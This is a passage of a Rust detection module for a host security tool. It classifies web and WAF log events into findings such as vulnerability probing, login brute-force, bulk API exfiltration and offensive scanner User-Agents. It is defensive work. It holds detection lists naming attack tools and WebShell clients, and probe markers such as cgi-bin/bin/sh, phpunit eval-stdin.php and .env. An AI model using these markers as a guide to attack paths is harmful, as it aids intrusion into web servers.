use crate::detectors::{
    evidence, field_is_allowlisted, string_field, DetectContext, Detector, EventIndex,
};
use crate::rules::model::RuleMetadata;
use sentinel_core::{Category, Finding, RawEvent, Severity};
use std::collections::{BTreeMap, BTreeSet};

pub struct WebDetector;

impl Detector for WebDetector {
    fn name(&self) -> &'static str {
        "web_rules"
    }

    fn rules(&self) -> Vec<RuleMetadata> {
        vec![
            RuleMetadata::new(
                "WEB-001",
                "Web vulnerability probing detected",
                Category::Web,
                Severity::Medium,
                "Web logs contain paths commonly used by automated vulnerability scanners.",
            ),
            RuleMetadata::new(
                "WEB-002",
                "Repeated web errors from one source",
                Category::Web,
                Severity::Low,
                "One source IP produced repeated 403/404 responses in the scanned window.",
            ),
            RuleMetadata::new(
                "WEB-003",
                "External WAF blocked web attack traffic",
                Category::Web,
                Severity::High,
                "An external WAF (Coraza, ModSecurity, or Cloudflare WAF) blocked or flagged attack requests from one source IP.",
            ),
            RuleMetadata::new(
                "WEB-004",
                "Web authentication or API credential brute-force",
                Category::Web,
                Severity::High,
                "One source IP sent repeated login/auth POST or 401/403/429 requests against authentication endpoints.",
            ),
            RuleMetadata::new(
                "WEB-005",
                "Known exploit scanner or WebShell client User-Agent",
                Category::Web,
                Severity::High,
                "One source IP sent web requests identifying itself as an offensive scanner or WebShell controller.",
            ),
            RuleMetadata::new(
                "WEB-006",
                "Suspected web API bulk data exfiltration",
                Category::Web,
                Severity::High,
                "One public IP downloaded an unusually large volume of data across repeated 200 responses on API/export endpoints.",
            ),
        ]
    }

    fn detect(&self, events: &[RawEvent], ctx: &DetectContext) -> Vec<Finding> {
        let mut findings = detect_web_events(
            events.iter().filter(|event| event.kind == "web_access"),
            ctx,
        );
        findings.extend(detect_waf_events(
            events.iter().filter(|event| event.kind == "waf_event"),
            ctx,
        ));
        findings
    }

    fn detect_indexed(
        &self,
        _events: &[RawEvent],
        index: &EventIndex<'_>,
        ctx: &DetectContext,
    ) -> Vec<Finding> {
        let mut findings = detect_web_events(index.kind("web_access"), ctx);
        findings.extend(detect_waf_events(index.kind("waf_event"), ctx));
        findings
    }
}

fn detect_web_events<'a>(
    events: impl IntoIterator<Item = &'a RawEvent>,
    ctx: &DetectContext,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut errors_by_ip: BTreeMap<String, usize> = BTreeMap::new();
    let mut probes = BTreeMap::<ProbeGroupKey, ProbeGroup>::new();
    let mut probe_ips = BTreeSet::<String>::new();
    let mut auth_bruteforce = BTreeMap::<String, AuthBruteforceGroup>::new();
    let mut bad_ua_groups = BTreeMap::<String, BadUaGroup>::new();
    let mut exfil_groups = BTreeMap::<String, BulkExfilGroup>::new();

    for event in events {
        let ip = string_field(event, "ip");
        if ip.is_empty() || field_is_allowlisted(&ip, &ctx.config.allowlist.ips) {
            continue;
        }
        if event.field("proxy_source_unresolved") == Some("true")
            && ctx.config.web.suppress_unresolved_trusted_proxy
        {
            continue;
        }
        let path = string_field(event, "path");
        let method = string_field(event, "method");
        let status = string_field(event, "status");
        let ua = string_field(event, "user_agent");
        let bytes_sent = event
            .field("bytes_sent")
            .and_then(|s| s.parse::<u64>().ok())
            .unwrap_or(0);

        if let Some(signature) = classify_probe_path(&path) {
            probe_ips.insert(ip.clone());
            let key = ProbeGroupKey { ip: ip.clone() };
            probes.entry(key).or_default().push(event, signature);
        }
        if let Some(tool) = match_malicious_user_agent(&ua) {
            let group = bad_ua_groups.entry(ip.clone()).or_default();
            group.count = group.count.saturating_add(1);
            group.tools.insert(tool.to_string());
            if group.sample_uas.len() < 3 {
                group.sample_uas.insert(ua.clone());
            }
            if group.sample_paths.len() < 5 && !path.is_empty() {
                group.sample_paths.insert(path.clone());
            }
            insert_nonempty(&mut group.log_sources, event.field("log_source"));
        }
        if is_auth_bruteforce_request(&method, &path, &status) {
            let group = auth_bruteforce.entry(ip.clone()).or_default();
            group.count = group.count.saturating_add(1);
            if matches!(status.as_str(), "401" | "403" | "429") {
                group.failed_count = group.failed_count.saturating_add(1);
            }
            if group.sample_paths.len() < 5 {
                group.sample_paths.insert(path.clone());
            }
            insert_nonempty(&mut group.statuses, Some(status.as_str()));
            insert_nonempty(&mut group.log_sources, event.field("log_source"));
        }
        if status == "200"
            && bytes_sent > 0
            && is_sensitive_data_api_path(&path)
            && ip
                .parse::<std::net::IpAddr>()
                .ok()
                .is_some_and(crate::utils::ip::is_public_remote_ip)
        {
            let group = exfil_groups.entry(ip.clone()).or_default();
            group.count = group.count.saturating_add(1);
            group.total_bytes = group.total_bytes.saturating_add(bytes_sent);
            if group.sample_paths.len() < 5 {
                group.sample_paths.insert(path.clone());
            }
            insert_nonempty(&mut group.log_sources, event.field("log_source"));
        }
        if matches!(event.field("status"), Some("403") | Some("404")) {
            *errors_by_ip.entry(ip).or_insert(0) += 1;
        }
    }

    findings.extend(
        probes
            .into_iter()
            .map(|(key, group)| web_probe_group(key, group, ctx)),
    );
    for (ip, group) in auth_bruteforce {
        if group.count >= WEB_AUTH_BRUTEFORCE_THRESHOLD
            && (group.failed_count >= 6 || group.count >= WEB_AUTH_BRUTEFORCE_THRESHOLD * 2)
        {
            findings.push(web_auth_bruteforce_finding(&ip, group, ctx));
        }
    }
    for (ip, group) in bad_ua_groups {
        findings.push(web_bad_ua_finding(&ip, group, ctx));
    }
    for (ip, group) in exfil_groups {
        if group.count >= WEB_BULK_EXFIL_MIN_REQUESTS
            && group.total_bytes >= WEB_BULK_EXFIL_MIN_BYTES
        {
            findings.push(web_bulk_exfil_finding(&ip, group, ctx));
        }
    }
    for (ip, count) in errors_by_ip {
        if !probe_ips.contains(&ip) && count >= ctx.config.web.error_burst_threshold {
            findings.push(web_error_burst(&ip, count, ctx));
        }
    }
    findings
}

const WEB_AUTH_BRUTEFORCE_THRESHOLD: usize = 12;
const WEB_BULK_EXFIL_MIN_REQUESTS: usize = 30;
const WEB_BULK_EXFIL_MIN_BYTES: u64 = 50 * 1024 * 1024;

#[derive(Default)]
struct AuthBruteforceGroup {
    count: usize,
    failed_count: usize,
    sample_paths: BTreeSet<String>,
    statuses: BTreeSet<String>,
    log_sources: BTreeSet<String>,
}

#[derive(Default)]
struct BadUaGroup {
    count: usize,
    tools: BTreeSet<String>,
    sample_uas: BTreeSet<String>,
    sample_paths: BTreeSet<String>,
    log_sources: BTreeSet<String>,
}

#[derive(Default)]
struct BulkExfilGroup {
    count: usize,
    total_bytes: u64,
    sample_paths: BTreeSet<String>,
    log_sources: BTreeSet<String>,
}

fn is_auth_bruteforce_request(method: &str, path: &str, status: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let path_only = lower.split('?').next().unwrap_or(&lower);
    let is_auth_endpoint = [
        "/login",
        "/signin",
        "/sign-in",
        "/wp-login.php",
        "/xmlrpc.php",
        "/oauth/token",
        "/api/auth/",
        "/api/v2/auth/login",
        "/api/login",
        "/admin/login",
        "/user/login",
        "/auth/login",
        "/auth/token",
    ]
    .iter()
    .any(|p| path_only.ends_with(p) || path_only.contains(p));
    if !is_auth_endpoint {
        return false;
    }
    method.eq_ignore_ascii_case("POST") || matches!(status, "401" | "403" | "429")
}

fn match_malicious_user_agent(ua: &str) -> Option<&'static str> {
    let lower = ua.trim().to_ascii_lowercase();
    if lower.is_empty() {
        return None;
    }
    for (needle, label) in [
        ("sqlmap", "sqlmap"),
        ("nikto", "nikto"),
        ("nuclei", "nuclei"),
        ("acunetix", "acunetix"),
        ("nessus", "nessus"),
        ("gobuster", "gobuster"),
        ("dirsearch", "dirsearch"),
        ("ffuf", "ffuf"),
        ("zgrab", "zgrab"),
        ("masscan", "masscan"),
        ("wfuzz", "wfuzz"),
        ("feroxbuster", "feroxbuster"),
        ("wpscan", "wpscan"),
        ("hydra", "hydra"),
        ("havij", "havij"),
        ("w3af", "w3af"),
        ("appscan", "appscan"),
        ("antsword", "antsword"),
        ("behinder", "behinder"),
        ("godzilla", "godzilla"),
    ] {
        if lower.contains(needle) {
            return Some(label);
        }
    }
    None
}

fn is_sensitive_data_api_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let path_only = lower.split('?').next().unwrap_or(&lower);
    // Exclude normal media, static assets, and software download archives
    for ext in [
        ".mp4", ".mkv", ".avi", ".webm", ".mov", ".mp3", ".flac", ".iso", ".img", ".deb", ".rpm",
        ".tar", ".gz", ".tgz", ".bz2", ".xz", ".zip", ".7z", ".rar", ".png", ".jpg", ".jpeg",
        ".gif", ".webp", ".ico", ".svg", ".woff", ".woff2", ".ttf", ".js", ".css", ".map",
        ".wasm", ".pdf",
    ] {
        if path_only.ends_with(ext) {
            return false;
        }
    }
    [
        "/api/",
        "/graphql",
        "/export",
        "/backup",
        "/dump",
        "/download",
        "/v1/",
        "/v2/",
    ]
    .iter()
    .any(|prefix| path_only.contains(prefix))
}

fn web_auth_bruteforce_finding(
    ip: &str,
    group: AuthBruteforceGroup,
    ctx: &DetectContext,
) -> Finding {
    Finding::new(
        &ctx.host_id,
        "Web authentication or API credential brute-force",
        "One source IP generated repeated login/auth attempts against web authentication endpoints.",
        Severity::High,
        Category::Web,
        "WEB-004",
        ip,
    )
    .with_confidence(sentinel_core::Confidence::High)
    .with_evidence_deduped_by(
        vec![
            evidence("ip", ip),
            evidence("request_count", group.count.to_string()),
            evidence("failed_count", group.failed_count.to_string()),
            evidence("statuses", join_set(&group.statuses)),
            evidence("sample_paths", join_set(&group.sample_paths)),
            evidence("log_sources", join_set(&group.log_sources)),
        ],
        &["ip"],
    )
    .with_impact(vec![
        "Automated credential stuffing or password guessing against web/API login endpoints may compromise accounts.".to_string(),
    ])
    .with_recommendations(vec![
        "Block the attacking IP and enforce MFA/rate-limiting on the targeted login route.".to_string(),
    ])
}

fn web_bad_ua_finding(ip: &str, group: BadUaGroup, ctx: &DetectContext) -> Finding {
    let tools = join_set(&group.tools);
    Finding::new(
        &ctx.host_id,
        "Known exploit scanner or WebShell client User-Agent",
        "Web access logs recorded an offensive vulnerability scanner or WebShell controller User-Agent.",
        Severity::High,
        Category::Web,
        "WEB-005",
        ip,
    )
    .with_confidence(sentinel_core::Confidence::High)
    .with_evidence_deduped_by(
        vec![
            evidence("ip", ip),
            evidence("scanner_tools", tools),
            evidence("request_count", group.count.to_string()),
            evidence("sample_user_agents", join_set(&group.sample_uas)),
            evidence("sample_paths", join_set(&group.sample_paths)),
            evidence("log_sources", join_set(&group.log_sources)),
        ],
        &["ip"],
    )
    .with_impact(vec![
        "Confirmed automated offensive tooling is actively probing or attempting to control web applications on this host.".to_string(),
    ])
    .with_recommendations(vec![
        "Allow LiteGuard active response to block the attacking IP and inspect targeted routes for any 200 responses.".to_string(),
    ])
}

fn web_bulk_exfil_finding(ip: &str, group: BulkExfilGroup, ctx: &DetectContext) -> Finding {
    let mb = group.total_bytes as f64 / (1024.0 * 1024.0);
    Finding::new(
        &ctx.host_id,
        "Suspected web API bulk data exfiltration",
        "One public IP pulled an unusually large response volume across repeated 200 requests on API/export routes.",
        Severity::High,
        Category::Web,
        "WEB-006",
        ip,
    )
    .with_confidence(sentinel_core::Confidence::Medium)
    .with_evidence_deduped_by(
        vec![
            evidence("ip", ip),
            evidence("request_count", group.count.to_string()),
            evidence("total_bytes", group.total_bytes.to_string()),
            evidence("total_mb", format!("{mb:.1}")),
            evidence("sample_paths", join_set(&group.sample_paths)),
            evidence("log_sources", join_set(&group.log_sources)),
        ],
        &["ip"],
    )
    .with_impact(vec![
        "Large sustained 200 responses to a single public IP on API/export routes may indicate IDOR enumeration, SQLi dumping, or unauthorized bulk scraping.".to_string(),
    ])
    .with_recommendations(vec![
        "Verify whether this IP belongs to an authorized client; if not, revoke exposed API keys/tokens and add pagination or rate limits.".to_string(),
    ])
}

#[derive(Default)]
struct WafGroup {
    count: usize,
    engines: BTreeSet<String>,
    actions: BTreeSet<String>,
    rule_ids: BTreeSet<String>,
    sample_paths: BTreeSet<String>,
    messages: BTreeSet<String>,
    log_sources: BTreeSet<String>,
}

fn detect_waf_events<'a>(
    events: impl IntoIterator<Item = &'a RawEvent>,
    ctx: &DetectContext,
) -> Vec<Finding> {
    let mut by_ip: BTreeMap<String, WafGroup> = BTreeMap::new();
    for event in events {
        let ip = string_field(event, "ip");
        if ip.is_empty() || field_is_allowlisted(&ip, &ctx.config.allowlist.ips) {
            continue;
        }
        if event.field("proxy_source_unresolved") == Some("true")
            && ctx.config.web.suppress_unresolved_trusted_proxy
        {
            continue;
        }
        let action = string_field(event, "waf_action").to_ascii_lowercase();
        if matches!(action.as_str(), "allow" | "pass" | "bypass") {
            continue;
        }
        let group = by_ip.entry(ip).or_default();
        group.count = group.count.saturating_add(1);
        if let Some(engine) = event.field("waf_engine").filter(|s| !s.is_empty()) {
            group.engines.insert(engine.to_string());
        }
        if !action.is_empty() {
            group.actions.insert(action);
        }
        if let Some(rid) = event.field("waf_rule_id").filter(|s| !s.is_empty()) {
            group.rule_ids.insert(rid.to_string());
        }
        if let Some(path) = event.field("path").filter(|s| !s.is_empty()) {
            if group.sample_paths.len() < 8 {
                group.sample_paths.insert(path.to_string());
            }
        }
        if let Some(msg) = event.field("waf_message").filter(|s| !s.is_empty()) {
            if group.messages.len() < 4 {
                group.messages.insert(msg.to_string());
            }
        }
        if let Some(src) = event.field("log_source").filter(|s| !s.is_empty()) {
            group.log_sources.insert(src.to_string());
        }
    }

    by_ip
        .into_iter()
        .map(|(ip, group)| {
            let engines = group.engines.into_iter().collect::<Vec<_>>().join(",");
            let actions = group.actions.into_iter().collect::<Vec<_>>().join(",");
            let rule_ids = group.rule_ids.into_iter().collect::<Vec<_>>().join(",");
            let sample_paths = group.sample_paths.into_iter().collect::<Vec<_>>().join(", ");
            let messages = group.messages.into_iter().collect::<Vec<_>>().join("; ");
            let log_sources = group.log_sources.into_iter().collect::<Vec<_>>().join(",");
            let mut ev = vec![
                evidence("ip", &ip),
                evidence("request_count", group.count.to_string()),
                evidence(
                    "waf_engine",
                    if engines.is_empty() {
                        "external_waf".to_string()
                    } else {
                        engines
                    },
                ),
                evidence(
                    "waf_action",
                    if actions.is_empty() {
                        "block".to_string()
                    } else {
                        actions
                    },
                ),
            ];
            if !rule_ids.is_empty() {
                ev.push(evidence("waf_rule_ids", rule_ids));
            }
            if !sample_paths.is_empty() {
                ev.push(evidence("sample_paths", sample_paths));
            }
            if !messages.is_empty() {
                ev.push(evidence("waf_messages", messages));
            }
            if !log_sources.is_empty() {
                ev.push(evidence("log_source", log_sources));
            }
            Finding::new(
                &ctx.host_id,
                "External WAF blocked web attack traffic",
                "An external WAF (Coraza, ModSecurity, or Cloudflare) intercepted malicious web requests from this IP.",
                Severity::High,
                Category::Web,
                "WEB-003",
                &ip,
            )
            .with_confidence(sentinel_core::Confidence::High)
            .with_evidence_deduped_by(ev, &["ip", "waf_engine"])
            .with_impact(vec![
                "Confirmed exploit or injection payloads were intercepted by the WAF; host-level IP blocking prevents follow-up probing on other services.".to_string(),
            ])
            .with_recommendations(vec![
                "Verify WAF rule matches and allow LiteGuard active response to enforce host-level firewall blocking.".to_string(),
                "Check web roots and PHP/app logs to confirm no payload bypassed the WAF.".to_string(),
            ])
        })
        .collect()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum ProbeFamily {
    EnvFile,
    GitExposure,
    SvnExposure,
    PhpUnitEvalStdin,
    CgiShellTraversal,
    CommandInjection,
    PhpConfigInjection,
    LfiFileRead,
    PhpStreamWrapper,
    JavaJndiInjection,
    SsrfMetadata,
    TemplateInjection,
    DeserializationProbe,
    SqlInjection,
    XssInjection,
    XxeInjection,
    CrlfInjection,
    RceFrameworkProbe,
    PathTraversal,
    PhpMyAdmin,
    WordpressAdmin,
    BoaForm,
    Actuator,
    ServerStatus,
    GenericCgi,
}

impl ProbeFamily {
    fn from_id(value: &str) -> Option<Self> {
        match value {
            "env_file" => Some(Self::EnvFile),
            "git_exposure" => Some(Self::GitExposure),
            "svn_exposure" => Some(Self::SvnExposure),
            "phpunit_eval_stdin" => Some(Self::PhpUnitEvalStdin),
            "cgi_shell_traversal" => Some(Self::CgiShellTraversal),
            "command_injection" => Some(Self::CommandInjection),
            "php_config_injection" => Some(Self::PhpConfigInjection),
            "lfi_file_read" => Some(Self::LfiFileRead),
            "php_stream_wrapper" => Some(Self::PhpStreamWrapper),
            "java_jndi_injection" => Some(Self::JavaJndiInjection),
            "ssrf_metadata" => Some(Self::SsrfMetadata),
            "template_injection" => Some(Self::TemplateInjection),
            "deserialization_probe" => Some(Self::DeserializationProbe),
            "sql_injection" => Some(Self::SqlInjection),
            "xss_injection" => Some(Self::XssInjection),
            "xxe_injection" => Some(Self::XxeInjection),
            "crlf_injection" => Some(Self::CrlfInjection),
            "rce_framework_probe" => Some(Self::RceFrameworkProbe),
            "path_traversal" => Some(Self::PathTraversal),
            "phpmyadmin" => Some(Self::PhpMyAdmin),
            "wordpress_admin" => Some(Self::WordpressAdmin),
            "boaform" => Some(Self::BoaForm),
            "actuator" => Some(Self::Actuator),
            "server_status" => Some(Self::ServerStatus),
            "generic_cgi" => Some(Self::GenericCgi),
            _ => None,
        }
    }

    fn id(self) -> &'static str {
        match self {
            Self::EnvFile => "env_file",
            Self::GitExposure => "git_exposure",
            Self::SvnExposure => "svn_exposure",
            Self::PhpUnitEvalStdin => "phpunit_eval_stdin",
            Self::CgiShellTraversal => "cgi_shell_traversal",
            Self::CommandInjection => "command_injection",
            Self::PhpConfigInjection => "php_config_injection",
            Self::LfiFileRead => "lfi_file_read",
            Self::PhpStreamWrapper => "php_stream_wrapper",
            Self::JavaJndiInjection => "java_jndi_injection",
            Self::SsrfMetadata => "ssrf_metadata",
            Self::TemplateInjection => "template_injection",
            Self::DeserializationProbe => "deserialization_probe",
            Self::SqlInjection => "sql_injection",
            Self::XssInjection => "xss_injection",
            Self::XxeInjection => "xxe_injection",
            Self::CrlfInjection => "crlf_injection",
            Self::RceFrameworkProbe => "rce_framework_probe",
            Self::PathTraversal => "path_traversal",
            Self::PhpMyAdmin => "phpmyadmin",
            Self::WordpressAdmin => "wordpress_admin",
            Self::BoaForm => "boaform",
            Self::Actuator => "actuator",
            Self::ServerStatus => "server_status",
            Self::GenericCgi => "generic_cgi",
        }
    }

    fn base_severity(self) -> Severity {
        match self {
            Self::CgiShellTraversal
            | Self::CommandInjection
            | Self::PhpConfigInjection
            | Self::LfiFileRead
            | Self::PhpStreamWrapper
            | Self::JavaJndiInjection
            | Self::SsrfMetadata
            | Self::TemplateInjection
            | Self::DeserializationProbe
            | Self::SqlInjection
            | Self::XssInjection
            | Self::XxeInjection
            | Self::CrlfInjection
            | Self::RceFrameworkProbe => Severity::Medium,
            _ => Severity::Low,
        }
    }

    fn success_severity(self) -> Severity {
        match self {
            Self::EnvFile
            | Self::GitExposure
            | Self::SvnExposure
            | Self::PhpUnitEvalStdin
            | Self::CgiShellTraversal
            | Self::CommandInjection
            | Self::PhpConfigInjection
            | Self::LfiFileRead
            | Self::PhpStreamWrapper
            | Self::JavaJndiInjection
            | Self::SsrfMetadata
            | Self::TemplateInjection
            | Self::DeserializationProbe
            | Self::SqlInjection
            | Self::XssInjection
            | Self::XxeInjection
            | Self::CrlfInjection
            | Self::RceFrameworkProbe
            | Self::PathTraversal => Severity::High,
            _ => Severity::Medium,
        }
    }

    fn protected_severity(self) -> Severity {
        match self {
            Self::EnvFile
            | Self::GitExposure
            | Self::SvnExposure
            | Self::PhpUnitEvalStdin
            | Self::CgiShellTraversal
            | Self::CommandInjection
            | Self::PhpConfigInjection
            | Self::LfiFileRead
            | Self::PhpStreamWrapper
            | Self::JavaJndiInjection
            | Self::SsrfMetadata
            | Self::TemplateInjection
            | Self::DeserializationProbe
            | Self::SqlInjection
            | Self::XssInjection
            | Self::XxeInjection
            | Self::CrlfInjection
            | Self::RceFrameworkProbe
            | Self::PathTraversal => Severity::Medium,
            _ => Severity::Low,
        }
    }

    fn is_exploit(self) -> bool {
        matches!(
            self,
            Self::CgiShellTraversal
                | Self::CommandInjection
                | Self::PhpConfigInjection
                | Self::LfiFileRead
                | Self::PhpStreamWrapper
                | Self::JavaJndiInjection
                | Self::SsrfMetadata
                | Self::TemplateInjection
                | Self::DeserializationProbe
                | Self::SqlInjection
                | Self::XssInjection
                | Self::XxeInjection
                | Self::CrlfInjection
                | Self::RceFrameworkProbe
                | Self::PhpUnitEvalStdin
        )
    }

    fn blocks_on_single_attempt(self) -> bool {
        matches!(
            self,
            Self::CgiShellTraversal
                | Self::CommandInjection
                | Self::PhpConfigInjection
                | Self::LfiFileRead
                | Self::PhpStreamWrapper
                | Self::JavaJndiInjection
                | Self::SsrfMetadata
                | Self::XxeInjection
                | Self::RceFrameworkProbe
                | Self::PhpUnitEvalStdin
        )
    }
}

pub(crate) fn probe_family_is_exploit(family: &str) -> bool {
    ProbeFamily::from_id(family).is_some_and(ProbeFamily::is_exploit)
}

pub(crate) fn probe_family_blocks_on_single_attempt(family: &str) -> bool {
    ProbeFamily::from_id(family).is_some_and(ProbeFamily::blocks_on_single_attempt)
}

pub(crate) fn storage_relevant_web_event(event: &RawEvent) -> bool {
    event.kind == "waf_event"
        || event
            .field("path")
            .is_some_and(|path| classify_probe_path(path).is_some())
        || event
            .field("user_agent")
            .is_some_and(|ua| match_malicious_user_agent(ua).is_some())
        || is_auth_bruteforce_request(
            event.field("method").unwrap_or(""),
            event.field("path").unwrap_or(""),
            event.field("status").unwrap_or(""),
        )
}

#[derive(Debug, Clone, Copy)]
struct ProbeSignature {
    family: ProbeFamily,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum ResponseProfile {
    Successful,
    Protected,
    Redirected,
    MissingOrRejected,
    ServerError,
    Unknown,
}

impl ResponseProfile {
    fn from_status(status: &str) -> Self {
        match status.parse::<u16>().ok() {
            Some(200..=299) => Self::Successful,
            Some(401 | 403) => Self::Protected,
            Some(300..=399) => Self::Redirected,
            Some(400..=499) => Self::MissingOrRejected,
            Some(500..=599) => Self::ServerError,
            _ => Self::Unknown,
        }
    }

    fn id(self) -> &'static str {
        match self {
            Self::Successful => "successful_response",
            Self::Protected => "protected_response",
            Self::Redirected => "redirected_response",
            Self::MissingOrRejected => "missing_or_rejected",
            Self::ServerError => "server_error",
            Self::Unknown => "unknown_response",
        }
    }

    fn severity_for(self, family: ProbeFamily) -> Severity {
        match self {
            Self::Successful => family.success_severity(),
            Self::Protected => family.protected_severity(),
            Self::ServerError => Severity::Medium,
            Self::Redirected | Self::MissingOrRejected | Self::Unknown => family.base_severity(),
        }
    }

    fn risk_rank(self) -> u8 {
        match self {
            Self::Successful => 5,
            Self::Protected => 4,
            Self::ServerError => 3,
            Self::MissingOrRejected => 2,
            Self::Redirected => 1,
            Self::Unknown => 0,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
struct ProbeGroupKey {
    ip: String,
}

#[derive(Debug, Default)]
struct ProbeGroup {
    count: usize,
    strongest_family: Option<ProbeFamily>,
    strongest_response: Option<ResponseProfile>,
    severity: Option<Severity>,
    families: BTreeSet<String>,
    responses: BTreeSet<String>,
    methods: BTreeSet<String>,
    statuses: BTreeSet<String>,
    log_sources: BTreeSet<String>,
    sample_paths: Vec<String>,
    source_is_trusted_proxy: bool,
    proxy_source_unresolved: bool,
    proxy_ips: BTreeSet<String>,
}

impl ProbeGroup {
    fn push(&mut self, event: &RawEvent, signature: ProbeSignature) {
        self.count += 1;
        let response = ResponseProfile::from_status(event.field("status").unwrap_or(""));
        let severity = response.severity_for(signature.family);
        self.severity = Some(max_severity(self.severity, severity));
        self.families.insert(signature.family.id().to_string());
        self.responses.insert(response.id().to_string());
        let candidate_rank = probe_pair_rank(signature.family, response, severity);
        let current_rank =
            self.strongest_family
                .zip(self.strongest_response)
                .map(|(family, response)| {
                    probe_pair_rank(family, response, response.severity_for(family))
                });
        if current_rank.map_or(true, |current| candidate_rank > current) {
            self.strongest_family = Some(signature.family);
            self.strongest_response = Some(response);
        }
        insert_nonempty(&mut self.methods, event.field("method"));
        insert_nonempty(&mut self.statuses, event.field("status"));
        insert_nonempty(&mut self.log_sources, event.field("log_source"));
        if event.field("source_is_trusted_proxy") == Some("true") {
            self.source_is_trusted_proxy = true;
            insert_nonempty(&mut self.proxy_ips, event.field("proxy_ip"));
        }
        if event.field("proxy_source_unresolved") == Some("true") {
            self.proxy_source_unresolved = true;
        }
        let path = string_field(event, "path");
        if !path.trim().is_empty()
            && !self.sample_paths.contains(&path)
            && self.sample_paths.len() < 5
        {
            self.sample_paths.push(path);
        }
    }
}

fn max_severity(current: Option<Severity>, candidate: Severity) -> Severity {
    match current {
        Some(current) if severity_rank(current) >= severity_rank(candidate) => current,
        _ => candidate,
    }
}

fn severity_rank(severity: Severity) -> u8 {
    match severity {
        Severity::Info => 0,
        Severity::Low => 1,
        Severity::Medium => 2,
        Severity::High => 3,
        Severity::Critical => 4,
    }
}

fn probe_family_rank(family: ProbeFamily) -> u8 {
    let severity_rank = severity_rank(family.success_severity());
    let exploit_rank = u8::from(family.is_exploit());
    severity_rank.saturating_mul(2).saturating_add(exploit_rank)
}

fn probe_pair_rank(family: ProbeFamily, response: ResponseProfile, severity: Severity) -> u16 {
    u16::from(severity_rank(severity)) * 100
        + u16::from(response.risk_rank()) * 10
        + u16::from(probe_family_rank(family))
}

fn insert_nonempty(values: &mut BTreeSet<String>, value: Option<&str>) {
    if let Some(value) = value.filter(|value| !value.trim().is_empty()) {
        values.insert(value.to_string());
    }
}

fn web_probe_group(key: ProbeGroupKey, group: ProbeGroup, ctx: &DetectContext) -> Finding {
    let family = group.strongest_family.unwrap_or(ProbeFamily::GenericCgi);
    let response = group.strongest_response.unwrap_or(ResponseProfile::Unknown);
    let subject = key.ip.clone();
    let severity = group.severity.unwrap_or(Severity::Low);
    let mut evidence_items = vec![
        evidence("ip", key.ip),
        evidence("probe_family", family.id()),
        evidence("probe_families", join_set(&group.families)),
        evidence("response_profile", response.id()),
        evidence("response_profiles", join_set(&group.responses)),
        evidence("request_count", group.count.to_string()),
        evidence("methods", join_set(&group.methods)),
        evidence("statuses", join_set(&group.statuses)),
        evidence("sample_paths", group.sample_paths.join(", ")),
        evidence("log_sources", join_set(&group.log_sources)),
    ];
    if group.source_is_trusted_proxy {
        evidence_items.push(evidence("source_is_trusted_proxy", "true"));
        evidence_items.push(evidence("proxy_ips", join_set(&group.proxy_ips)));
    }
    if group.proxy_source_unresolved {
        evidence_items.push(evidence("proxy_source_unresolved", "true"));
    }

    Finding::new(
        &ctx.host_id,
        "Web vulnerability probing detected",
        "Web requests match a known probing family. Similar paths from the same source are aggregated to reduce alert noise.",
        severity,
        Category::Web,
        "WEB-001",
        subject,
    )
    .with_evidence_deduped_by(evidence_items, &["ip"])
    .with_recommendations(vec![
        "Review whether any probe path returned a successful or protected response.".to_string(),
        "Correlate with file changes and process anomalies around the same time.".to_string(),
    ])
}

fn join_set(values: &BTreeSet<String>) -> String {
    values.iter().cloned().collect::<Vec<_>>().join(", ")
}

fn web_error_burst(ip: &str, count: usize, ctx: &DetectContext) -> Finding {
    Finding::new(
        &ctx.host_id,
        "Repeated web errors from one source",
        "One source IP generated many 403/404 responses in the scanned log window.",
        Severity::Low,
        Category::Web,
        "WEB-002",
        ip,
    )
    .with_evidence(vec![
        evidence("ip", ip),
        evidence("error_count", count.to_string()),
    ])
    .with_recommendations(vec![
        "Treat this as context unless it correlates with successful requests or host changes."
            .to_string(),
    ])
}

#[cfg(test)]
fn is_probe_path(path: &str) -> bool {
    classify_probe_path(path).is_some()
}

#[cfg(test)]
fn contains_attack_payload(path: &str) -> bool {
    let normalized = NormalizedPath::new(path);
    normalized.contains_command_payload() || normalized.contains_sql_payload()
}

fn classify_probe_path(path: &str) -> Option<ProbeSignature> {
    let normalized = NormalizedPath::new(path);
    if normalized.contains("cgi-bin") && normalized.contains("bin/sh") {
        return Some(ProbeSignature {
            family: ProbeFamily::CgiShellTraversal,
        });
    }
    if normalized.contains_command_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::CommandInjection,
        });
    }
    if normalized.contains_php_config_injection_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::PhpConfigInjection,
        });
    }
    if normalized.contains_lfi_file_read_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::LfiFileRead,
        });
    }
    if normalized.contains_php_stream_wrapper_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::PhpStreamWrapper,
        });
    }
    if normalized.contains_java_jndi_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::JavaJndiInjection,
        });
    }
    if normalized.contains_ssrf_metadata_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::SsrfMetadata,
        });
    }
    if normalized.contains_template_injection_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::TemplateInjection,
        });
    }
    if normalized.contains_deserialization_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::DeserializationProbe,
        });
    }
    if normalized.contains_sql_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::SqlInjection,
        });
    }
    if normalized.contains_xxe_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::XxeInjection,
        });
    }
    if normalized.contains_rce_framework_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::RceFrameworkProbe,
        });
    }
    if normalized.contains_crlf_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::CrlfInjection,
        });
    }
    if normalized.contains_xss_payload() {
        return Some(ProbeSignature {
            family: ProbeFamily::XssInjection,
        });
    }
    if normalized.contains("vendor/phpunit") && normalized.contains("eval-stdin.php") {
        return Some(ProbeSignature {
            family: ProbeFamily::PhpUnitEvalStdin,
        });
    }
    for (marker, family) in [
        (".env", ProbeFamily::EnvFile),
